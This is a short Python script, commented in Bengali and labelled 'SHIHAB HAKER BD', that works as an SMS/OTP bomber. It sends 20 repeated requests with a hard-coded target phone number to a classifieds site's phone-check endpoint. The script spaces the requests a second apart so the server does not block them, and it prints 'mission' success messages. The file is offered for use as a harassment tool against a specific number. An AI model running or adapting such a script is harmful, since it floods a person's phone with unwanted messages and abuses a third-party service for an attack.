import requests
import time

target_number = "01586072109"  # এখানে তোমার টার্গেট নম্বর
total_sms = 20                 # কতগুলো মেসেজ পাঠাবে

print("\n" + "="*40)
print("🔥  SHIHAB HAKER BD - MISSION STARTED  🔥")
print("="*40 + "\n")

# এই এপিআইটি বাংলাদেশে খুব দ্রুত কাজ করে
url = "https://bikroy.com/data/is-number-registered"

for i in range(total_sms):
    try:
        # বাংলাদেশের লোকাল সার্ভিস দিয়ে ওটিপি পাঠানো
        response = requests.get(f"{url}?phone={target_number}")
        print(f"[✔] MISSION {i+1}: SUCCESSFUL ✅")
    except:
        print(f"[✘] MISSION {i+1}: FAILED ❌")
    
    time.sleep(1) # ১ সেকেন্ড গ্যাপ যাতে সার্ভার ব্লক না করে

print("\n" + "="*40)
print("🏁  ALL TARGETED SMS SENT SUCCESSFULLY!  🏁")
print("="*40)
